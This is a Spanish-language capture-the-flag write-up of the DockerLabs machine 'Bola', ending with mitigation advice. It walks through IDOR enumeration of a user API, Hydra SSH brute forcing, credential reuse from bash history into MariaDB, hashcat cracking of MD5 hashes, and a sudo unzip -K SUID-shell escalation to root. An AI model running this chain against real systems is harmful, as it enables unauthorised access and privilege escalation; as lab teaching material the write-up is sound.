# Bola — Writeup (DockerLabs)

> **Broken Object Level Authorization (BOLA / IDOR)** → enumeración de usuarios por la API → fuerza bruta SSH → pivoting por MariaDB → crackeo de hashes → escalada de privilegios con `unzip` (sudo NOPASSWD) hasta **root**.

**Autor:** pablo
**Plataforma:** [DockerLabs](https://dockerlabs.es/)
**Fecha:** 2026-12-03

> **Nota de autoría:** La máquina ha sido resuelta por el autor. Este documento se ha redactado y maquetado con ayuda de IA a partir de los comandos, pruebas y capturas propias del autor. No se ha inventado ningún resultado ni comando: todo lo que aparece procede de las evidencias recogidas durante la resolución.

---

## Índice

- [Ficha técnica](#ficha-técnica)
- [Resumen del reto](#resumen-del-reto)
- [1. Preparación del entorno](#1-preparación-del-entorno)
- [2. Reconocimiento](#2-reconocimiento)
  - [2.1 Conectividad](#21-conectividad)
  - [2.2 Escaneo de puertos](#22-escaneo-de-puertos)
  - [2.3 Identificación de servicios](#23-identificación-de-servicios)
- [3. Enumeración de la API (BOLA / IDOR)](#3-enumeración-de-la-api-bola--idor)
  - [3.1 ¿Qué es BOLA?](#31-qué-es-bola)
  - [3.2 Script de enumeración](#32-script-de-enumeración)
  - [3.3 Extracción de usuarios válidos](#33-extracción-de-usuarios-válidos)
- [4. Explotación — Fuerza bruta SSH](#4-explotación--fuerza-bruta-ssh)
- [5. Acceso al sistema](#5-acceso-al-sistema)
- [6. Pivoting — MariaDB y hashes](#6-pivoting--mariadb-y-hashes)
  - [6.1 Enumeración post-explotación](#61-enumeración-post-explotación)
  - [6.2 Acceso a MariaDB](#62-acceso-a-mariadb)
  - [6.3 Crackeo de hashes](#63-crackeo-de-hashes)
  - [6.4 Cambio de usuario a baluadmin](#64-cambio-de-usuario-a-baluadmin)
- [7. Escalada de privilegios — unzip (GTFOBins)](#7-escalada-de-privilegios--unzip-gtfobins)
- [8. Botín final (root)](#8-botín-final-root)
- [9. Conclusiones](#9-conclusiones)
  - [9.1 Resumen de la intrusión](#91-resumen-de-la-intrusión)
  - [9.2 Lecciones y mitigaciones](#92-lecciones-y-mitigaciones)

---

## Ficha técnica

| Campo | Valor |
|---|---|
| **Máquina** | Bola |
| **Plataforma** | DockerLabs |
| **Dificultad** | Medio |
| **Entorno** | Kali Linux (contenedor desplegado en local) |
| **IP atacante** | 172.17.0.1 (host Docker) |
| **IP objetivo** | 172.17.0.2 |
| **Puertos abiertos** | 22/tcp (SSH), 12345/tcp (HTTP — API JSON) |
| **Vector principal** | BOLA/IDOR en la API → fuerza bruta SSH |
| **Escalada de privilegios** | `sudo unzip` (NOPASSWD) mediante técnica de GTFOBins |
| **Acceso final** | root |

---

## Resumen del reto

El nombre de la máquina es una pista directa: **Bola = Broken Object Level Authorization**, la vulnerabilidad **API1:2023** del OWASP API Security Top 10 (coloquialmente **IDOR**). El servicio web del puerto `12345` expone un endpoint `/user/<id>` que **devuelve los datos de cualquier usuario sin comprobar autorización**, simplemente iterando el identificador numérico.

Enumerando esos identificadores se obtiene una lista de nombres de usuario válidos del sistema. Con esa lista se realiza un ataque de fuerza bruta por SSH que revela credenciales débiles (`steven:steven`). Ya dentro, el historial de bash delata el uso de MariaDB, cuya base de datos `secretito` almacena hashes MD5 de los usuarios. Tras crackearlos con `rockyou`, se obtiene la contraseña de `baluadmin`, que puede ejecutar `unzip` como `root` sin contraseña. Explotando esa capacidad mediante la técnica documentada en **GTFOBins** se consigue una shell con permisos de **root**.

---

## 1. Preparación del entorno

Descargamos el `.zip` de la máquina, lo descomprimimos y ejecutamos el script de despliegue, que levanta el contenedor vulnerable y nos informa de su dirección IP.

```bash
sudo bash auto_deploy.sh bola.tar
# auto_deploy.sh   Script de DockerLabs que importa la imagen y arranca el contenedor
# bola.tar         Imagen de la máquina vulnerable a desplegar
```

![Despliegue de la máquina Bola en DockerLabs; la IP asignada es 172.17.0.2](images/01-despliegue-maquina.png)
*Figura 1: Despliegue de la máquina. La IP asignada al objetivo es `172.17.0.2`.*

Creamos una estructura de carpetas para mantener ordenadas las evidencias de cada fase (escaneos, scripts, contenido extraído, exploits):

```bash
mkdir nmap content exploits scripts
# nmap      Resultados de los escaneos
# content   Hashes, ficheros y botín extraído
# scripts   Scripts auxiliares (enumeración, etc.)
# exploits  Exploits o payloads utilizados
```

![Creación de las carpetas de trabajo nmap, content, exploits y scripts](images/03-estructura-carpetas.png)
*Figura 2: Estructura de carpetas de trabajo.*

---

## 2. Reconocimiento

### 2.1 Conectividad

Comprobamos que tenemos alcance con la máquina objetivo. El `ttl=64` es coherente con un host Linux.

```bash
ping -c 3 172.17.0.2
# -c 3   Envía únicamente 3 paquetes ICMP
```

![Ping correcto a 172.17.0.2, 3 paquetes recibidos, 0% de pérdida, ttl=64](images/02-ping-conectividad.png)
*Figura 3: Conectividad confirmada (0% de pérdida, `ttl=64` → Linux).*

### 2.2 Escaneo de puertos

Lanzamos un escaneo completo de los 65535 puertos TCP para descubrir toda la superficie de ataque.

```bash
sudo nmap -sS -p- --open -Pn --disable-arp-ping -n --min-rate 5000 172.17.0.2
# -sS                 Escaneo TCP SYN (sigiloso, no completa la conexión)
# -p-                 Escanea los 65535 puertos
# --open              Muestra solo los puertos abiertos
# -Pn                 No hace ping previo (asume el host activo)
# --disable-arp-ping  Desactiva el descubrimiento por ARP
# -n                  No resuelve DNS (más rápido)
# --min-rate 5000     Fuerza un mínimo de 5000 paquetes/segundo
```

![Escaneo nmap que revela los puertos 22/tcp (ssh) y 12345/tcp (netbus) abiertos](images/04-nmap-puertos.png)
*Figura 4: Dos puertos abiertos — `22/tcp` (SSH) y `12345/tcp`.*

### 2.3 Identificación de servicios

Sobre los puertos encontrados, realizamos un escaneo dirigido con detección de versiones y scripts por defecto.

```bash
sudo nmap -sCV -p22,12345 172.17.0.2 -oN bola.txt
# -sC          Lanza los scripts NSE por defecto
# -sV          Detecta versiones de los servicios
# -p22,12345   Solo los puertos ya descubiertos
# -oN bola.txt Guarda la salida en formato normal
```

![Detección de versiones: SSH OpenSSH 9.2p1 y un servidor HTTP Werkzeug sirviendo JSON en el puerto 12345](images/05-nmap-servicios.png)
*Figura 5: `22` → OpenSSH 9.2p1 (Debian); `12345` → HTTP **Werkzeug 2.2.2 (Python 3.11.2)** que responde `application/json`.*

El detalle clave: el puerto `12345` es una **aplicación web en Flask/Werkzeug que devuelve JSON** (`Site doesn't have a title (application/json)`). No es una web convencional, sino una **API**. Esto, junto al nombre de la máquina, apunta directamente a una vulnerabilidad de autorización a nivel de objeto.

---

## 3. Enumeración de la API (BOLA / IDOR)

### 3.1 ¿Qué es BOLA?

**BOLA (Broken Object Level Authorization)** —también conocida como **IDOR (Insecure Direct Object Reference)**— ocurre cuando una API recibe el identificador de un objeto (p. ej. `/user/1`) y devuelve el recurso **sin verificar que el solicitante tenga permiso** para acceder a él. Al ser los IDs predecibles (números consecutivos), un atacante puede iterarlos y volcar información de **todos** los objetos.

Al navegar a `http://172.17.0.2:12345/user/1` la API responde con los datos de un usuario. Como el ID es un entero secuencial, automatizamos la petición para recorrerlos todos.

### 3.2 Script de enumeración

Creamos un pequeño script que recorre los identificadores y formatea la respuesta JSON con `jq`:

```bash
#!/bin/bash
for i in {1..25}; do
  curl -s -X GET http://172.17.0.2:12345/user/$i | jq
done
# -s   curl en modo silencioso (sin barra de progreso)
# jq   Formatea e identa el JSON para leerlo con comodidad
```
> El script completo está disponible en [`scripts/userenum.sh`](scripts/userenum.sh).

![Edición del script userenum.sh en nano con el bucle for y curl contra el endpoint /user/](images/06-script-userenum.png)
*Figura 6: Script `userenum.sh` para enumerar el endpoint `/user/<id>`.*

Al ejecutarlo, la API nos devuelve el email, el ID y el nombre de usuario de cada registro:

```bash
./userenum.sh
```

![Salida JSON del script mostrando usuarios alice, bob, charlie, diana con sus emails e IDs](images/07-userenum-json.png)
*Figura 7: La API filtra `email`, `id` y `username` de cada usuario. Confirmada la vulnerabilidad BOLA.*

### 3.3 Extracción de usuarios válidos

La enumeración llega hasta **20 usuarios**. En lugar de copiarlos a mano, filtramos únicamente el campo `username` con `grep` y `cut`, y lo redirigimos a un fichero:

```bash
./userenum.sh | grep username | cut -d'"' -f4
# grep username   Se queda solo con las líneas que contienen "username"
# cut -d'"' -f4   Usa la comilla doble como delimitador y toma el 4º campo (el valor)
```

![Lista limpia de nombres de usuario extraída con grep y cut: alice, bob, charlie, etc.](images/08-userenum-grep-cut.png)
*Figura 8: Extracción limpia de los nombres de usuario con `grep` + `cut`.*

Volcamos la lista final a `usernames.txt`, que usaremos como diccionario de usuarios:

```bash
./userenum.sh | grep username | cut -d'"' -f4 > usernames.txt
cat usernames.txt
```

![Contenido de usernames.txt con la lista de 20 usuarios válidos](images/09-usernames-txt.png)
*Figura 9: Fichero `usernames.txt` con los 20 usuarios válidos del sistema.*

---

## 4. Explotación — Fuerza bruta SSH

Con la lista de usuarios válidos, atacamos el servicio SSH por fuerza bruta. Un truco habitual en máquinas de iniciación es que **la contraseña coincide con el propio nombre de usuario**, así que probamos el mismo fichero como diccionario de usuarios *y* de contraseñas:

```bash
hydra -L usernames.txt -P usernames.txt ssh://172.17.0.2 -t 4 -u -v
# -L usernames.txt   Lista de usuarios a probar
# -P usernames.txt   Lista de contraseñas (reutilizamos la misma lista)
# ssh://172.17.0.2   Servicio y objetivo
# -t 4               4 tareas en paralelo
# -u                 Itera por usuarios antes que por contraseñas
# -v                 Modo verboso
```

![Hydra encuentra las credenciales válidas steven:steven por SSH](images/10-hydra-ssh.png)
*Figura 10: Hydra encuentra credenciales válidas → **`steven : steven`**.*

**Nota —** Reutilizar `usernames.txt` como diccionario de contraseñas reduce el espacio de búsqueda a 20×20 = 400 intentos y acierta precisamente porque la política de contraseñas es inexistente. Si no hubiera funcionado, el siguiente paso natural sería un diccionario real como `rockyou.txt`.

---

## 5. Acceso al sistema

Accedemos a la máquina por SSH con las credenciales obtenidas:

```bash
ssh steven@172.17.0.2
# Contraseña: steven
```

![Acceso SSH correcto como el usuario steven](images/11-ssh-acceso.png)
*Figura 11: Acceso conseguido como `steven`.*

---

## 6. Pivoting — MariaDB y hashes

### 6.1 Enumeración post-explotación

Revisamos qué otros usuarios con shell existen en el sistema; aparecen posibles objetivos para la escalada:

```bash
cat /etc/passwd | grep bash
# Filtramos los usuarios que tienen /bin/bash como shell
```

![Usuarios con shell bash: root, steven y baluadmin](images/12-etc-passwd.png)
*Figura 12: Además de `steven`, existe el usuario **`baluadmin`** (uid 1001) — candidato para la escalada.*

El historial de comandos de `steven` revela que ha estado usando **MySQL/MariaDB** y manipulando un fichero `.zip`:

```bash
cat .bash_history
```

![Historial de bash de steven mostrando conexiones a mysql y manipulación de secretitosecretazo.zip](images/13-bash-history.png)
*Figura 13: El `.bash_history` delata conexiones a MariaDB con `mysql -u steven -psteven` y un `secretitosecretazo.zip`.*

Confirmamos que MariaDB está escuchando **únicamente en localhost** (`127.0.0.1:3306`), por eso no apareció en el escaneo externo:

```bash
ss -tuln
# -t  Puertos TCP
# -u  Puertos UDP
# -l  Solo los que están en escucha (listening)
# -n  Muestra puertos numéricos (sin resolver nombres de servicio)
```

![Salida de ss -tuln mostrando MariaDB en 127.0.0.1:3306 y los puertos 22 y 12345](images/14-ss-tuln.png)
*Figura 14: MariaDB (`3306`) escuchando solo en `127.0.0.1` — accesible únicamente desde dentro.*

### 6.2 Acceso a MariaDB

Nos conectamos a MariaDB con las credenciales vistas en el historial y exploramos las bases de datos:

```bash
mysql -h localhost -u steven -psteven
# -h localhost   Conecta al servidor local
# -u steven      Usuario
# -psteven       Contraseña (sin espacio tras -p)
```

Dentro de la consola de MariaDB (**estos comandos NO van en la terminal normal, sino dentro del prompt `MariaDB [...]>`**):

```sql
show databases;
use secretito;
show tables;
select * from usuarios;
```

![Bases de datos de MariaDB, entre ellas secretito](images/15-mysql-databases.png)
*Figura 15: Existe una base de datos personalizada llamada **`secretito`**.*

![Tabla usuarios con los hashes de alice, bob, charlie, baluadmin y diana](images/16-mysql-usuarios.png)
*Figura 16: La tabla `usuarios` contiene parejas usuario/hash, incluido el de **`baluadmin`**.*

Para exportar los hashes en un formato cómodo para crackear, concatenamos usuario y hash:

```sql
select concat(usuario,':',password) from usuarios;
```

![Consulta concat usuario:password lista para exportar](images/17-mysql-concat.png)
*Figura 17: Volcado `usuario:hash` listo para copiar.*

Guardamos el resultado en un fichero `hashes` dentro de la carpeta `content`:

```
alice:8bdffaa69d328c1d4ae3aeadc97de223
bob:d8578edf8458ce06fbc5bb76a58c5ca4
charlie:e99a18c428cb38d5f260853678922e03
baluadmin:aa87ddc5b4c24406d26ddad771ef44b0
diana:e10adc3949ba59abbe56e057f20f883e
```

![Fichero hashes editado en nano con las cinco parejas usuario:hash](images/18-hashes-fichero.png)
*Figura 18: Fichero `hashes` con los cinco hashes MD5.*

### 6.3 Crackeo de hashes

Son hashes **MD5** (32 caracteres hexadecimales). Los crackeamos con **hashcat** y el diccionario `rockyou`:

```bash
hashcat -a 0 -m 0 hashes /usr/share/wordlists/rockyou.txt --username
# -a 0        Ataque por diccionario (straight)
# -m 0        Tipo de hash: MD5
# hashes      Fichero con los hashes (en formato usuario:hash)
# rockyou.txt Diccionario de contraseñas
# --username  Indica que cada línea lleva un usuario delante del hash
```

![Comando hashcat para crackear los hashes MD5 con rockyou](images/19-hashcat-comando.png)
*Figura 19: Lanzamiento de hashcat (MD5, diccionario `rockyou`).*

![Resultado de hashcat mostrando las contraseñas crackeadas, baluadmin:estrella entre ellas](images/20-hashcat-crackeo.png)
*Figura 20: Hashes crackeados. El que nos interesa: **`baluadmin : estrella`**.*

| Usuario | Hash (MD5) | Contraseña |
|---|---|---|
| diana | `e10adc3949ba59abbe56e057f20f883e` | `123456` |
| charlie | `e99a18c428cb38d5f260853678922e03` | `abc123` |
| bob | `d8578edf8458ce06fbc5bb76a58c5ca4` | `qwerty` |
| **baluadmin** | `aa87ddc5b4c24406d26ddad771ef44b0` | **`estrella`** |

### 6.4 Cambio de usuario a baluadmin

Desde la sesión de `steven`, cambiamos al usuario `baluadmin` con la contraseña recién crackeada:

```bash
su baluadmin
# Contraseña: estrella
```

![Cambio de usuario a baluadmin con la contraseña estrella tras varios intentos](images/21-su-baluadmin.png)
*Figura 21: Convertidos en **`baluadmin`** con la contraseña `estrella`.*

---

## 7. Escalada de privilegios — unzip (GTFOBins)

Comprobamos qué puede ejecutar `baluadmin` con privilegios de `sudo`:

```bash
sudo -l
# Lista los comandos que el usuario actual puede ejecutar como sudo
```

![sudo -l muestra que baluadmin puede ejecutar /usr/bin/unzip como root sin contraseña](images/22-sudo-l-unzip.png)
*Figura 22: `baluadmin` puede ejecutar **`/usr/bin/unzip`** como `root` **sin contraseña** (`NOPASSWD`).*

Consultamos **[GTFOBins](https://gtfobins.github.io/gtfobins/unzip/)** para `unzip`. La técnica aprovecha la opción `-K` de `unzip`, que **conserva los bits SUID/SGID** de los ficheros al extraerlos. La idea:

1. Copiamos una shell (`/bin/sh`) y le ponemos el bit SUID.
2. La comprimimos en un zip (que guarda esos permisos).
3. La extraemos **como root** con `unzip -K`, de modo que el `sh` resultante **queda propiedad de root y con SUID**.
4. Lo ejecutamos con `-p` para conservar privilegios → shell de root.

![Página de GTFOBins para unzip describiendo la escalada mediante sudo y la opción -K](images/23-gtfobins-unzip.png)
*Figura 23: Técnica de GTFOBins para `unzip` (preservación de bits SUID con `-K`).*

Ejecución de los pasos (en `/tmp`, que es escribible):

```bash
cd /tmp/
cp /bin/sh .            # Copiamos una shell
chmod +s ./sh          # Le ponemos el bit SUID (rwsr-sr-x)
zip shell.zip ./sh     # La comprimimos conservando sus permisos
sudo unzip -K shell.zip # La extraemos COMO ROOT; -K conserva el SUID
# Responder 'y' al preguntar si se reemplaza sh
```

![Secuencia completa: cp, chmod +s, zip y sudo unzip -K para preparar la shell SUID](images/24-escalada-zip.png)
*Figura 24: Preparación de la shell SUID y extracción con `sudo unzip -K`. Tras la extracción, `sh` pasa a ser `-rwsr-sr-x 1 root root`.*

Con el `sh` ya propiedad de `root` y con SUID, lo ejecutamos preservando privilegios:

```bash
./sh -p
# -p   Evita que la shell descarte los privilegios SUID
whoami
```

![Shell de root obtenida; whoami devuelve root](images/25-root-shell.png)
*Figura 25: `sh` es ahora `-rwsr-sr-x 1 root root`. Al lanzar `./sh -p`, `whoami` devuelve **`root`**. Máquina comprometida.*

---

## 8. Botín final (root)

Ya como `root`, recuperamos el `secretitosecretazo.zip` que vimos en el historial y lo descomprimimos para leer su contenido:

```bash
unzip secretitosecretazo.zip
cat sorpresitajiji.txt
```

![Descompresión del zip final y lectura de sorpresitajiji.txt con las credenciales de root](images/26-flag-final.png)
*Figura 26: Contenido final → `root:pedazodepasswordchaval`.*

---

## 9. Conclusiones

### 9.1 Resumen de la intrusión

1. **Reconocimiento:** dos puertos abiertos — SSH (22) y una API JSON en Flask/Werkzeug (12345).
2. **BOLA/IDOR:** el endpoint `/user/<id>` devuelve datos de cualquier usuario sin autorización; iterando los IDs se enumeran 20 usuarios válidos.
3. **Fuerza bruta SSH:** con la lista de usuarios y contraseñas = usuario, Hydra obtiene `steven:steven`.
4. **Pivoting:** el historial de bash revela MariaDB; la BD `secretito` contiene hashes MD5.
5. **Crackeo:** `rockyou` + hashcat devuelven `baluadmin:estrella`.
6. **Escalada:** `baluadmin` puede ejecutar `unzip` como root (NOPASSWD); la técnica de GTFOBins con `-K` genera una shell SUID de root.
7. **Root:** acceso total y lectura del botín final.

### 9.2 Lecciones y mitigaciones

- **Autorización a nivel de objeto (BOLA):** validar en cada petición que el usuario autenticado tiene permiso sobre el objeto solicitado. Evitar identificadores secuenciales predecibles (usar UUID) y aplicar control de acceso del lado servidor.
- **Exposición de información por la API:** no devolver listados completos ni datos sensibles (usuarios, correos) a solicitantes no autorizados.
- **Políticas de contraseñas:** prohibir contraseñas triviales o iguales al nombre de usuario; aplicar bloqueo tras varios intentos fallidos y, preferiblemente, autenticación por clave en SSH.
- **Almacenamiento de credenciales:** MD5 sin salt es inseguro y crackeable al instante. Usar algoritmos lentos y con salt (bcrypt, Argon2).
- **Principio de mínimo privilegio en sudo:** no conceder binarios como `unzip` (ni otros de GTFOBins) con `NOPASSWD`. Revisar periódicamente las reglas de `sudoers`.
- **Segmentación:** aunque MariaDB solo escuchaba en localhost, las credenciales en texto claro dentro del historial facilitaron el pivoting; evitar contraseñas en línea de comandos (quedan en `.bash_history`).

---

<p align="center"><i>Writeup de la máquina <b>Bola</b> (DockerLabs) · Autor: pablo · Redacción y maquetación asistidas por IA a partir de evidencias propias.</i></p>
